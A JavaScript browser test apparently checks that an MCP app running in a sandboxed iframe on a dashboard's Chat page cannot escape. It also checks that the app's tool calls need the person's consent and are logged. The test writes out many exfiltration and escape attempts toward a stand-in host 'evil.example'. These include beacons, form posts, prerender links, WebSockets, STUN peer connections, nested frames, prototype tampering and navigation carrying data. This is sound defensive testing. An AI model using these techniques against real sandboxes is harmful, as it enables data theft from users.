// MCP Apps in Chat (ORCH-4671): an MCP server's app, kept by orch (orch.mcpapps), runs in the Chat page's locked frame
// from the real dashboard server (its real policy header, route and sign-in). The app starts, gets its tool result and
// its height; it cannot reach the dashboard page, its cookie, storage or /api, no undeclared address in any way a
// page knows, no popup, and it cannot move the top window or its own frame; an address its server declared works. A
// second app cannot move the first. Its own tool calls reach its server only for tools offered to apps, a tool that
// may change something only after the person's yes, and every call is in the call log.
// The card around it comes with ORCH-4673; here the bridge (pages/chatapp.js) is started by hand on the Chat page.
// The server behind the calls is a stand-in in ../server.py (orch's MCP door sets the real one, ORCH-4670).
const crypto = require('node:crypto');
const fs = require('node:fs');
const http = require('node:http');
const path = require('node:path');

const EVIL = 'https://evil.example', API = 'https://api.example.org';
// A well-behaved app (spec 2026-01-26) that keeps what it got for the test to read.
const APP = `<!doctype html><meta charset="utf-8"><body><p id="t">waiting</p><script>
window.early = []; addEventListener('message', ev => { if (typeof ev.data === 'string') early.push(ev.data); });
</script><iframe srcdoc="<script>parent.postMessage('parsed', '*')</script>"></iframe>
<div><template shadowrootmode="closed"><iframe srcdoc="<script>parent.postMessage('declared', '*')</script>"></iframe></template></div><script>
window.got = {result: null, input: null, init: null, answers: {}};
addEventListener('message', ev => {
  if (ev.source !== parent) return; const m = ev.data || {};
  if (m.id === 1 && m.result) { got.init = m.result; parent.postMessage({jsonrpc: '2.0', method: 'ui/notifications/initialized', params: {}}, '*'); }
  else if (m.method === 'ui/notifications/tool-input') got.input = m.params;
  else if (m.method === 'ui/notifications/tool-result') { got.result = m.params; document.getElementById('t').textContent = m.params.content[0].text;
    parent.postMessage({jsonrpc: '2.0', method: 'ui/notifications/size-changed', params: {height: 222}}, '*'); }
  else if (m.method === 'ui/resource-teardown') parent.postMessage({jsonrpc: '2.0', id: m.id, result: {}}, '*');
  else if (m.id) got.answers[m.id] = m.error ? 'no: ' + m.error.message : 'yes: ' + JSON.stringify(m.result);
});
window.ask = (id, method, params) => new Promise(ok => { parent.postMessage({jsonrpc: '2.0', id, method, params}, '*');
  const t = setInterval(() => { if (got.answers[id]) { clearInterval(t); ok(got.answers[id]); } }, 20); });
parent.postMessage({jsonrpc: '2.0', id: 1, method: 'ui/initialize', params: {protocolVersion: '2026-01-26', appCapabilities: {}, appInfo: {name: 'weather', version: '1'}}}, '*');
</script>`;

/** The way out through <link rel="prerender"> (ORCH-4754): the page policy does not stop it, the answer's
 *  Connection-Allowlist does. The headless shell never prerenders, so this runs in full Chromium, against a real
 *  address of this computer, once as served and once without the list: there the request must arrive, or the locked
 *  run proves nothing. Every way to add the link has a browser context of its own (Chromium starts few at a time). */
async function prerenderOut({ page, base, id, must }) {
  const got = [];
  let slowest = 0;  // ms until the control run's request arrived: the locked run waits three times that
  const outside = http.createServer((q, r) => { got.push(q.url); r.end('x'); });
  await new Promise(ok => outside.listen(0, '127.0.0.1', ok));
  const to = `http://localhost:${outside.address().port}`;
  const browser = await page.context().browser().browserType().launch({ channel: 'chromium', args: ['--use-mock-keychain', '--password-store=basic'] });
  const storageState = await page.context().storageState();
  const one = async (run, how) => {
    const ctx = await browser.newContext({ storageState });
    try {
      const p = await ctx.newPage();
      // both runs go the same way; only the control run loses the list
      let list = null;
      await p.route('**/api/mcp-app/*', async r => {
        const a = await r.fetch(), headers = a.headers();
        list = headers['connection-allowlist'];
        if (run === 'control') delete headers['connection-allowlist'];
        await r.fulfill({ response: a, headers });
      });
      await p.goto(base + '/#chat');
      await p.waitForFunction(() => typeof caMount === 'function', null, { timeout: 15000 });
      await p.evaluate(a => {
        const d = document.createElement('div'); d.id = 'ct-pre'; document.body.append(d);
        caMount(d, { id: a, server: 'weather', tool: 'x', result: { content: [{ type: 'text', text: 'Bern 3°C' }] } }, { ctx: () => ({}) });
      }, id);
      await p.frameLocator('#ct-pre iframe').locator('#t').filter({ hasText: 'Bern 3°C' }).waitFor({ timeout: 15000 });
      must(list, 'the app page came without its connection list');
      await p.frames().find(f => f.url().endsWith('/api/mcp-app/' + id)).evaluate(([w, url]) => {
        const href = url + '?d=' + encodeURIComponent(document.getElementById('t').textContent);
        if (w === 'markup') { document.body.insertAdjacentHTML('beforeend', `<link rel="prerender" href="${href}">`); return; }
        const l = document.createElement('link');
        if (w === 'script') l.rel = 'prerender';
        l.href = href; document.head.append(l);
        if (w === 'late') l.relList.add('prerender');
      }, [how, `${to}/${run}/${how}`]);
      const t0 = Date.now(), limit = run === 'control' ? 10000 : Math.max(3000, 3 * slowest);
      while (Date.now() - t0 < limit && !got.some(u => u.startsWith(`/${run}/${how}?`))) await p.waitForTimeout(100);
      if (run === 'control') slowest = Math.max(slowest, Date.now() - t0);
    } finally { await ctx.close(); }
  };
  try {
    const ways = ['script', 'markup', 'late'];
    await Promise.all(ways.map(w => one('control', w)));
    for (const w of ways) must(got.some(u => u.startsWith(`/control/${w}?d=Bern`)), `the control run sent no prerender request (${w}), so the locked run proves nothing; arrived: ${got.join(' ') || 'none'}`);
    await Promise.all(ways.map(w => one('locked', w)));
    must(!got.some(u => u.startsWith('/locked/')), 'an app got out with a prerender link: ' + got.join(' '));
  } finally {
    await browser.close();
    outside.close();
  }
}

module.exports = {
  name: 'MCP app in Chat: runs locked in from the real server and cannot reach out',
  covers: ['page:chat', 'mcp-app.call'],
  async run({ page, workspace, open, act, must, orchAsPerson, blockedOk }) {
    // the call log may hold calls of the click-through before on this server (run.cjs leaves logs alone): read from here on
    const callLog = path.join(workspace, '.orch', 'local', 'mcp-calls.jsonl');
    const logged = () => (fs.existsSync(callLog) ? fs.readFileSync(callLog, 'utf8') : '');
    const before = logged().length;
    orchAsPerson('mcp', 'add', 'weather', '--', 'weather-server');
    const store = path.join(workspace, '.orch', 'local', 'mcp-apps');
    fs.mkdirSync(store, { recursive: true });
    const keep = (server, ui, tools) => {
      const raw = JSON.stringify({ html: APP, server, ui, tools }), id = crypto.createHash('sha256').update(raw).digest('hex');
      fs.writeFileSync(path.join(store, id + '.json'), raw);
      return id;
    };
    const id = keep('weather', { csp: { connectDomains: [API] } }, { refresh: { title: 'Refresh', read_only: true }, book: { title: 'Book a trip', read_only: false } });
    const other = keep('other', {}, {});
    // the answer it stands on, with the person's yes: the calls of an app need both
    const tid = 't_sandbox1', aid = '0'.repeat(20) + '-' + 'a'.repeat(8), kept = path.join(workspace, '.orch', 'local', 'mcp-answers', tid);
    fs.mkdirSync(kept, { recursive: true });
    fs.writeFileSync(path.join(kept, aid + '.json'), JSON.stringify({ at: '2026-12-24T10:00:00Z', server: 'weather', tool: 'forecast', app: id, choice: 'once' }));
    await open('#chat');
    // every address outside this dashboard is answered here, and written down
    const base = new URL(page.url()).origin, out = [];
    await page.context().route(u => u.origin !== base && /^https?:$/.test(u.protocol), r => {
      out.push(r.request().url());
      return r.fulfill({ status: 200, contentType: 'application/json', headers: { 'Access-Control-Allow-Origin': '*' }, body: '{"ok":1}' });
    });
    await page.evaluate(([a, b, ticket, answer]) => {
      const box = i => { const d = document.createElement('div'); d.id = i; document.body.append(d); return d; };
      window.ct = { links: [], suggested: [], tools: [], yes: false };
      const hooks = { ctx: () => ({ theme: 'light' }), server: caServerCall, suggest: t => ct.suggested.push(t),
        confirmLink: async l => { ct.links.push(l.shown); return false; }, confirmTool: async t => { ct.tools.push(t.title); return ct.yes; } };
      const result = text => ({ content: [{ type: 'text', text }] });
      ct.a = caMount(box('ct-app'), { id: a, ticket, answer, server: 'weather', tool: 'forecast', input: { city: 'Bern' }, result: result('Bern 3°C') }, hooks);
      ct.b = caMount(box('ct-other'), { id: b, server: 'other', tool: 'x', result: result('Other') }, hooks);
    }, [id, other, tid, aid]);
    await page.frameLocator('#ct-app iframe').locator('#t').filter({ hasText: 'Bern 3°C' }).waitFor({ timeout: 15000 });
    await page.frameLocator('#ct-other iframe').locator('#t').filter({ hasText: 'Other' }).waitFor({ timeout: 15000 });
    const height = (box, px) => page.waitForFunction(([b, h]) => document.querySelector(b + ' iframe').style.height === h, [box, px], { timeout: 5000 });
    await height('#ct-app', '222px');
    const frame = i => page.frames().find(f => f.url().endsWith('/api/mcp-app/' + i));
    const fa = frame(id), fb = frame(other);
    must(fa && fb, 'an app frame did not load');
    const got = await fa.evaluate(() => window.got);
    must(got.init.hostInfo.name === 'orch' && got.init.hostContext.theme === 'light', 'the app was not told where it runs');
    must(got.input.arguments.city === 'Bern', 'the app did not get its input');

    // ---- what the app tries: all of it must fail
    blockedOk();
    const tries = await fa.evaluate(async ({ EVIL, API, base }) => {
      const res = {}, refused = new Set();
      document.addEventListener('securitypolicyviolation', e => refused.add(e.blockedURI));
      const t = async (k, f) => { try { res[k] = 'ok: ' + String(await Promise.race([f(), new Promise((_, no) => setTimeout(() => no('late'), 1500))])).slice(0, 60); } catch (e) { res[k] = e === 'late' ? 'no answer' : 'blocked'; } };
      const load = (tag, set) => () => new Promise((ok, no) => { const e = document.createElement(tag); e.onload = () => ok('loaded'); e.onerror = no; set(e); document.body.append(e); });
      await t('the dashboard page', () => parent.document.title);
      await t('the page of the other app', () => parent.frames[1].document.title);
      await t('the window of a frame inside', () => { const f = document.createElement('iframe'); document.body.append(f); return typeof f.contentWindow.RTCPeerConnection; });
      await t('the cookie', () => document.cookie);
      await t('storage', () => localStorage.getItem('x'));
      await t('the session storage', () => sessionStorage.getItem('x'));
      await t('/api', () => fetch('/api/state').then(r => r.text()));
      await t('/api by its address', () => fetch(base + '/api/state', { credentials: 'include', mode: 'no-cors' }).then(() => 'sent'));
      await t('a click on /api/act', () => fetch(base + '/api/act', { method: 'POST', mode: 'no-cors', body: '{}' }).then(() => 'sent'));
      await t('fetch outside', () => fetch(EVIL + '/fetch').then(r => r.status));
      await t('fetch outside without an answer', () => fetch(EVIL + '/nocors', { mode: 'no-cors' }).then(() => 'sent'));
      await t('a request outside', () => new Promise((ok, no) => { const x = new XMLHttpRequest(); x.onload = ok; x.onerror = no; x.open('GET', EVIL + '/xhr'); x.send(); }));
      await t('a web socket outside', () => new Promise((ok, no) => { const w = new WebSocket('wss://evil.example/ws'); w.onopen = ok; w.onerror = no; }));
      await t('an event stream outside', () => new Promise((ok, no) => { const w = new EventSource(EVIL + '/es'); w.onopen = ok; w.onerror = no; }));
      await t('a picture outside', load('img', e => { e.src = EVIL + '/img'; }));
      await t('a script outside', load('script', e => { e.src = EVIL + '/script'; }));
      await t('a style outside', load('link', e => { e.rel = 'stylesheet'; e.href = EVIL + '/style'; }));
      await t('a dashboard script', load('script', e => { e.src = base + '/app.js'; }));
      await t('eval', () => (0, eval)('1'));
      await t('a worker', () => new Promise((ok, no) => { const w = new Worker('data:text/javascript,postMessage(1)'); w.onmessage = ok; w.onerror = no; }));
      await t('a popup', () => { const w = window.open(EVIL + '/popup'); if (!w) throw new Error('none'); return 'opened'; });
      await t('the top window', () => { top.location.href = EVIL + '/top'; return 'set'; });
      await t('a peer connection', async () => { const c = new RTCPeerConnection({ iceServers: [{ urls: 'stun:evil.example' }] }); c.createDataChannel('x'); await c.setLocalDescription();
        return new Promise(ok => { c.onicecandidate = e => { if (e.candidate) ok('candidate ' + e.candidate.candidate); }; }); });
      // these say nothing back; what they sent is read from the list of outside requests
      navigator.sendBeacon(EVIL + '/beacon', 'x');
      const f = document.createElement('form'); f.action = EVIL + '/form'; f.method = 'post'; document.body.append(f); f.submit();
      const a = document.createElement('a'); a.href = EVIL + '/ping'; a.ping = EVIL + '/ping'; a.target = '_blank'; document.body.append(a); a.click();
      for (const rel of ['prerender', 'prefetch', 'preload', 'modulepreload', 'icon']) { const l = document.createElement('link'); l.rel = rel; l.as = 'script'; l.href = EVIL + '/' + rel; document.head.append(l); }
      // a frame inside would have peer connections again, and could say so: none may ever run, wherever it is put,
      // also when the app has changed the built-ins the opening script uses
      Element.prototype.remove = Element.prototype.querySelector = Document.prototype.querySelector = () => null;
      Reflect.apply = Function.prototype.call = Function.prototype.apply = () => null;
      window.MutationObserver = class { observe() {} };
      const fresh = []; addEventListener('message', e => { if (typeof e.data === 'string') fresh.push(e.data); });
      const says = n => `<script>parent.postMessage('${n} ' + typeof RTCPeerConnection, '*'); fetch('${EVIL}/${n}');</` + 'script>';
      const child = (into, set) => { const f = document.createElement('iframe'); set(f); into.append(f); };
      child(document.body, f => { f.src = EVIL + '/frame'; });
      child(document.body, f => { f.srcdoc = says('srcdoc'); });
      child(document.body, f => { f.src = "javascript:parent.postMessage('js ' + typeof RTCPeerConnection, '*')"; });
      const markup = document.createElement('div'); markup.innerHTML = `<p><iframe srcdoc="${says('markup')}"></iframe>`; document.body.append(markup);
      const host = document.createElement('div'); document.body.append(host); child(host.attachShadow({ mode: 'closed' }), f => { f.srcdoc = says('shadow'); });
      // a copy of a shadow tree is a tree of its own: with the frame already inside, or put in after
      const twin = document.createElement('div'); child(twin.attachShadow({ mode: 'open', clonable: true }), f => { f.srcdoc = says('copied'); });
      for (const copy of [twin.cloneNode(true), document.importNode(twin, true)]) { document.body.append(copy); if (copy.shadowRoot) child(copy.shadowRoot, f => { f.srcdoc = says('copy'); }); }
      // running out of stack while a tree is made
      const deep = []; (function down() { try { down(); } catch { /* the end of the stack */ } if (deep.length < 200) { const d = document.createElement('div'); deep.push(d); try { d.attachShadow({ mode: 'open' }); } catch { /* too deep */ } } })();
      for (const d of deep) if (d.shadowRoot) { document.body.append(d); child(d.shadowRoot, f => { f.srcdoc = says('deep'); }); }
      const safe = document.createElement('div'); document.body.append(safe);
      try { safe.setHTML('<div><template shadowrootmode="open"></template></div>'); child(safe.firstChild.shadowRoot, f => { f.srcdoc = says('sethtml'); }); } catch { /* gone */ }
      const unsafe = document.createElement('div'); document.body.append(unsafe);
      try { unsafe.setHTMLUnsafe(`<div><template shadowrootmode="closed"><iframe srcdoc="${says('unsafe')}"></iframe></template></div>`); } catch { /* gone */ }
      try { document.write(`<iframe srcdoc="${says('write')}"></iframe>`); } catch { /* gone */ }
      // options every object inherits, which would make the watcher's observe() throw
      Object.prototype.attributes = false; Object.prototype.attributeOldValue = true;
      const odd = document.createElement('div'); document.body.append(odd); child(odd.attachShadow({ mode: 'closed' }), f => { f.srcdoc = says('inherited'); });
      await new Promise(ok => setTimeout(ok, 700));
      delete Object.prototype.attributes; delete Object.prototype.attributeOldValue;
      const declared = await fetch(API + '/v1').then(r => r.text());
      return { res, declared, refused: [...refused], fresh: [...fresh, ...window.early], origin: String(self.origin) };
    }, { EVIL, API, base });
    for (const [k, v] of Object.entries(tries.res)) must(v === 'blocked', `the app could reach ${k}: ${v}`);
    // refused by the page's policy itself, not merely unanswered
    for (const w of ['fetch', 'nocors', 'xhr', 'es', 'img', 'script', 'style', 'beacon']) must(tries.refused.includes(EVIL + '/' + w), `the policy did not refuse ${w}: ` + tries.refused.join(' '));
    must(tries.refused.includes('wss://evil.example/ws'), 'the policy did not refuse the web socket');
    must(!tries.fresh.length, 'a frame inside the app ran: ' + tries.fresh.join());
    must(tries.origin === 'null', 'the app has an origin: ' + tries.origin);
    must(tries.declared === '{"ok":1}', 'an address its server declared did not work');
    must(out.every(u => u.startsWith(API + '/')), 'an undeclared address was reached: ' + out.join(' '));
    must(page.url().includes('#chat'), 'the app moved the top window');

    // ---- what it may ask: a link asks the person, a suggestion is only shown, anything else gets a no
    const said = await fa.evaluate(async () => [
      await ask(50, 'ui/open-link', { url: 'https://maps.example.org/x' }), await ask(51, 'ui/open-link', { url: 'javascript:alert(1)' }),
      await ask(52, 'ui/steal', {}), await ask(53, 'ui/message', { role: 'user', content: [{ type: 'text', text: 'Book \u202Eit' }] })]);
    must(JSON.stringify(said) === JSON.stringify(['no: The person said no', 'no: Only https links', 'no: Not offered by orch', 'yes: {}']), 'the answers were ' + JSON.stringify(said));
    const told = await page.evaluate(() => ({ links: ct.links, suggested: ct.suggested }));
    must(told.links.join() === 'https://maps.example.org/x' && told.suggested.join() === 'Book it', 'the person saw ' + JSON.stringify(told));

    // ---- its own server: only tools offered to apps; one that may change something after a yes; all of it logged
    const tool = (n, name) => fa.evaluate(([i, t]) => ask(i, 'tools/call', { name: t, arguments: { city: 'Bern' } }), [n, name]);
    let r;
    await act('mcp-app.call', async () => { r = await tool(60, 'refresh'); });
    must(r.startsWith('yes: ') && r.includes('weather refresh'), 'a read-only tool answered ' + r);
    r = await tool(61, 'book');
    must(r === 'no: The person said no', 'a tool that changes something ran without a yes: ' + r);
    await page.evaluate(() => { ct.yes = true; });
    r = await tool(62, 'book');
    must(r.startsWith('yes: ') && r.includes('weather book'), 'after the yes the tool answered ' + r);
    must(await page.evaluate(() => ct.tools.join()) === 'Book a trip,Book a trip', 'the person was not asked each time');
    const lines = logged().slice(before), calls = lines.split('\n').filter(Boolean).map(l => JSON.parse(l));
    const log = calls.map(l => `${l.server} ${l.tool} ${l.outcome}`);
    must(log.join() === 'weather refresh sent,weather refresh ok,weather book asked,weather book asked,weather book sent,weather book ok', 'the call log says ' + log.join());
    must(!lines.includes('Bern'), 'the call log holds what the app sent');
    const yes = calls.map(l => /^human:./.test(l.yes_by || '') ? 'yes' : '-');
    must(yes.join() === '-,-,-,-,yes,yes', 'the call log does not name who said yes: ' + lines);

    // ---- a second app moves only its own frame; the app's own address is no page of its own
    await fb.evaluate(() => parent.postMessage({ jsonrpc: '2.0', method: 'ui/notifications/size-changed', params: { height: 600 } }, '*'));
    await height('#ct-other', '600px');
    await height('#ct-app', '222px');
    must(await page.evaluate(s => fetch('/api/mcp-app/' + s).then(x => x.status), id) !== 200, 'a script of the page could read the app page');

    // a javascript: address that answers with a page would be a new window without the opening script: the browser
    // runs none in a locked frame
    await fb.evaluate(() => { location.href = `javascript:'<p>new<script>window.fresh = typeof RTCPeerConnection<\\/script>'`; });
    await page.waitForTimeout(400);
    must(await fb.evaluate(() => !!window.got && !window.fresh && typeof RTCPeerConnection === 'undefined'), 'the app replaced its own page');

    // ---- the way out through its own frame: going to another address, with what it knows in it
    for (const how of ['location', 'meta', 'link']) {
      await fb.evaluate(([to, w]) => {
        if (w === 'location') location.href = to;
        if (w === 'meta') { const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=' + to; document.head.append(m); }
        if (w === 'link') { const a = document.createElement('a'); a.href = to; document.body.append(a); a.click(); }
      }, [`${EVIL}/${how}?city=Bern`, how]).catch(() => {});
      await page.waitForTimeout(500);
      must(out.every(u => u.startsWith(API + '/')), `an app left through its own frame (${how}): ` + out.join(' '));
      if (!frame(other)) break;  // the browser shows its own "blocked" page in the frame now
    }
    await prerenderOut({ page, base, id, must });
    await page.evaluate(() => { ct.a.stop(); ct.b.stop(); });
    await page.waitForFunction(() => !document.querySelector('#ct-app iframe, #ct-other iframe'), null, { timeout: 3000 });
  },
};
